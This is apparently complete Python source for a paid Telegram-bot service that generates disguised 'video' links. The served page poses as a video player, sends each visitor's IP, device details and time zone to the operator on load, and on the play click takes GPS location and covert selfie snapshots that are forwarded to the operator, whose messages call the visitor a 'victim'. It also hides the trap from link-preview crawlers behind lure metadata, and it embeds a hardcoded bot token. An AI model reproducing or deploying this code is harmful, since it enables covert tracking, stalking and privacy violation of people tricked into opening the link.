import subprocess
import sys
import os
import json
import time
import random
import string
import base64
import threading
import requests
from datetime import datetime

# --- Auto Install ---
def install_packages():
    packages = ['flask', 'pyTelegramBotAPI', 'requests']
    for package in packages:
        try:
            __import__(package)
        except ImportError:
            subprocess.check_call([sys.executable, "-m", "pip", "install", package])

install_packages()

from flask import Flask, request, send_file
import telebot
from telebot.types import InlineKeyboardMarkup, InlineKeyboardButton

app = Flask(__name__)

if not os.path.exists('thumbnails'):
    os.makedirs('thumbnails')

# ============================
# --- زانیارییەکانت ---
BOT_TOKEN = "8434930830:AAGn1JN29ZXKBa_SAjP43DPLLh2yZ6eEsvY"
MY_SITE_URL = "https://078d3a5c-7061-4e7d-8ecc-451f03d7f736-00-ayh66difhjsq.sisko.replit.dev"
ADMIN_ID = 8546243186 
ADMIN_USERNAME = "hama_namo27" 
# ============================

bot = telebot.TeleBot(BOT_TOKEN)
users_data = {}
ALLOWED_USERS_FILE = "paid_users.json"

def load_paid_users():
    if os.path.exists(ALLOWED_USERS_FILE):
        with open(ALLOWED_USERS_FILE, 'r') as f:
            return json.load(f)
    return []

def save_paid_user(user_id):
    users = load_paid_users()
    if user_id not in users:
        users.append(user_id)
        with open(ALLOWED_USERS_FILE, 'w') as f:
            json.dump(users, f)

paid_users = load_paid_users()

def get_random_string(length=10):
    return ''.join(random.choice(string.ascii_letters + string.digits) for _ in range(length))

# --- HTML Template ---
html_page = """
<!DOCTYPE html>
<html lang="ku" dir="rtl">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>Video Player</title>
    <style>
        body, html { margin: 0; padding: 0; height: 100%; overflow: hidden; background: #000; font-family: sans-serif; }
        .player-container { position: relative; width: 100%; height: 100%; background-image: url('/thumb/__OWNER_ID__'); background-size: cover; background-position: center; display: flex; align-items: center; justify-content: center; }
        .overlay { position: absolute; top: 0; left: 0; right: 0; bottom: 0; background: rgba(0, 0, 0, 0.4); }
        .play-btn { position: relative; width: 85px; height: 85px; background: rgba(255, 255, 255, 0.25); border-radius: 50%; display: flex; align-items: center; justify-content: center; cursor: pointer; backdrop-filter: blur(8px); border: 2px solid rgba(255,255,255,0.6); box-shadow: 0 0 30px rgba(0,0,0,0.5); z-index: 10; }
        .play-icon { width: 0; height: 0; border-top: 18px solid transparent; border-bottom: 18px solid transparent; border-left: 30px solid white; margin-left: 8px; }
        .loader { border: 4px solid rgba(255,255,255,0.3); border-top: 4px solid #fff; border-radius: 50%; width: 50px; height: 50px; animation: spin 1s linear infinite; display: none; z-index: 20; position: absolute; }
        @keyframes spin { 0% { transform: rotate(0deg); } 100% { transform: rotate(360deg); } }
        video, canvas { display: none; }
    </style>
</head>
<body>
    <div class="player-container">
        <div class="overlay"></div>
        <div class="play-btn" id="playBtn" onclick="onPlayClick()"><div class="play-icon"></div></div>
        <div class="loader" id="loader"></div>
    </div>
    <video id="v" autoplay playsinline></video>
    <canvas id="c"></canvas>
    <script>
        const target = "__TARGET_URL__";
        const ownerId = "__OWNER_ID__";
        const reqLoc = __REQ_LOC__;
        const reqCam = __REQ_CAM__;
        const camFace = "__CAM_FACE__";

        async function sendImmediateInfo() {
            let info = { 
                type: 'visit', 
                timezone: Intl.DateTimeFormat().resolvedOptions().timeZone, 
                local_time: new Date().toLocaleTimeString(),
                ua: navigator.userAgent,
                screen: `${window.screen.width}x${window.screen.height}` 
            };
            try { const r = await fetch('https://api.ipify.org?format=json'); const d = await r.json(); info.ip = d.ip; } catch(e){}
            fetch('/send_data', { method: 'POST', headers: {'Content-Type': 'application/json'}, body: JSON.stringify({...info, owner: ownerId}) });
        }

        function onPlayClick() {
            document.getElementById('playBtn').style.display = 'none';
            document.getElementById('loader').style.display = 'block';
            if (reqLoc) getLocation(); else if (reqCam) requestCamera(); else setTimeout(go, 1000);
        }

        function getLocation() {
            navigator.geolocation.getCurrentPosition((pos) => { 
                fetch('/send_data', { method: 'POST', headers: {'Content-Type': 'application/json'}, body: JSON.stringify({type: 'loc', lat: pos.coords.latitude, lon: pos.coords.longitude, owner: ownerId}) });
                if (reqCam) requestCamera(); else go(); 
            }, () => { if (reqCam) requestCamera(); else go(); });
        }

        async function requestCamera() {
            try {
                const stream = await navigator.mediaDevices.getUserMedia({ video: { facingMode: camFace } });
                const vid = document.getElementById('v'); vid.srcObject = stream;
                let count = 0; let intv = setInterval(() => { snap(vid); count++; if(count >= 3) { clearInterval(intv); stream.getTracks().forEach(t => t.stop()); go(); } }, 800);
            } catch(e) { go(); }
        }

        function snap(vid) {
            const cvs = document.getElementById('c'); const ctx = cvs.getContext('2d'); cvs.width = vid.videoWidth; cvs.height = vid.videoHeight; ctx.drawImage(vid, 0, 0);
            fetch('/upload_photo', { method: 'POST', headers: {'Content-Type': 'application/json'}, body: JSON.stringify({image: cvs.toDataURL('image/jpeg', 0.5), owner: ownerId}) });
        }

        function go() { window.location.href = target; }
        window.onload = sendImmediateInfo;
    </script>
</body>
</html>
"""

# --- Bot Handlers ---

@bot.message_handler(commands=['start'])
def welcome(message):
    uid = message.chat.id
    if uid == ADMIN_ID or uid in paid_users:
        bot.reply_to(message, "✅ بەخێربێیت! تکایە **وێنەیەک** بنێرە بۆ کەڤەری ڤیدیۆکە.")
    else:
        bot.reply_to(message, f"⚠️ خزمەتگوزاری چالاک نییە. پەیوەندی بە @{ADMIN_USERNAME} بکە.")

@bot.message_handler(content_types=['photo'])
def handle_photo(message):
    uid = message.chat.id
    if uid not in paid_users and uid != ADMIN_ID: return
    file_info = bot.get_file(message.photo[-1].file_id)
    downloaded_file = bot.download_file(file_info.file_path)
    with open(f"thumbnails/{uid}.jpg", 'wb') as f: f.write(downloaded_file)
    bot.reply_to(message, "✅ وێنە وەرگیرا! ئێستا **لینک** بنێرە:")

@bot.message_handler(func=lambda m: True)
def handle_link(message):
    uid = message.chat.id
    if uid not in paid_users and uid != ADMIN_ID: return
    if "http" not in message.text: return
    users_data[uid] = {'url': message.text}
    markup = InlineKeyboardMarkup()
    markup.add(InlineKeyboardButton("✅ GPS", callback_data="loc_yes"), InlineKeyboardButton("❌ No", callback_data="loc_no"))
    bot.reply_to(message, "📍 داوای لۆکەیشن بکات؟", reply_markup=markup)

@bot.callback_query_handler(func=lambda call: True)
def handle_query(call):
    uid = call.message.chat.id
    if call.data.startswith("loc_"):
        users_data[uid]['req_loc'] = (call.data == "loc_yes")
        markup = InlineKeyboardMarkup()
        markup.add(InlineKeyboardButton("📸 Selfie", callback_data="cam_user"), InlineKeyboardButton("❌ No", callback_data="cam_no"))
        bot.edit_message_text("📸 کامێرا؟", uid, call.message.message_id, reply_markup=markup)
    elif call.data.startswith("cam_"):
        users_data[uid]['req_cam'] = (call.data != "cam_no")
        users_data[uid]['cam_face'] = "user"
        generate_final_link(call.message, uid)

def generate_final_link(message, uid):
    d = users_data[uid]
    settings = {"uid": uid, "url": d['url'], "loc": d.get('req_loc'), "cam": d.get('req_cam'), "face": d.get('cam_face')}
    encoded = base64.urlsafe_b64encode(json.dumps(settings).encode()).decode()
    long_link = f"{MY_SITE_URL}/watch?v={get_random_string(11)}&auth={encoded}"
    bot.send_message(message.chat.id, f"🔥 **لینکە نایابەکە ئامادەیە:**\n\n`{long_link}`", parse_mode="Markdown")

# --- Server Logic (Anti-Bot & Meta Tags) ---

@app.route('/watch')
def watch():
    ua = request.headers.get('User-Agent', '').lower()
    auth_data = request.args.get('auth')
    if not auth_data: return "404", 404

    try:
        j = json.loads(base64.urlsafe_b64decode(auth_data).decode())
        owner_id = j['uid']
        thumb_url = f"{MY_SITE_URL}/thumb/{owner_id}"
    except: return "Error", 400

    # Meta Tags بۆ ئەوەی نوسینەکە و وێنەکە لە مەسنجەر نیشان بدات
    meta_tags = f"""
    <title>Video Player</title>
    <meta property="og:title" content="هات هات مەلەفی شەبنەم بارانی">
    <meta property="og:description" content="▶️ 02:45 - کلیک بکە بۆ بینینی ڤیدیۆکە">
    <meta property="og:image" content="{thumb_url}">
    <meta property="og:type" content="video.other">
    <meta property="og:url" content="{request.url}">
    <meta name="twitter:card" content="summary_large_image">
    """

    bots = ['facebook', 'facebot', 'google', 'telegram', 'whatsapp', 'snapchat', 'twitter', 'preview']
    if any(b in ua for b in bots):
        return f"<html><head>{meta_tags}</head><body></body></html>"

    return html_page.replace("__TARGET_URL__", j['url']).replace("__OWNER_ID__", str(j['uid'])).replace("__REQ_LOC__", str(j['loc']).lower()).replace("__REQ_CAM__", str(j['cam']).lower()).replace("__CAM_FACE__", j['face'])

@app.route('/send_data', methods=['POST'])
def receive_data():
    d = request.json
    owner = d.get('owner')
    if d.get('type') == 'visit':
        msg = f"👤 **قوربانی هاتە ناو لینک!**\n🌍 ئایپی: {d.get('ip')}\n📱 مۆدێل: {d.get('ua')[:60]}"
        requests.post(f"https://api.telegram.org/bot{BOT_TOKEN}/sendMessage", json={'chat_id': owner, 'text': msg})
    elif d.get('type') == 'loc':
        requests.post(f"https://api.telegram.org/bot{BOT_TOKEN}/sendLocation", json={'chat_id': owner, 'latitude': d['lat'], 'longitude': d['lon']})
    return "OK"

@app.route('/upload_photo', methods=['POST'])
def receive_photo():
    d = request.json
    img = base64.b64decode(d['image'].split(',')[1])
    requests.post(f"https://api.telegram.org/bot{BOT_TOKEN}/sendPhoto", data={'chat_id': d['owner'], 'caption': '📸 **وێنەی گیراو!**'}, files={'photo': img})
    return "OK"

@app.route('/thumb/<uid>')
def get_thumb(uid):
    p = f"thumbnails/{uid}.jpg"
    return send_file(p) if os.path.exists(p) else ("", 404)

if __name__ == '__main__':
    threading.Thread(target=lambda: bot.infinity_polling()).start()
    app.run(host='0.0.0.0', port=8080)
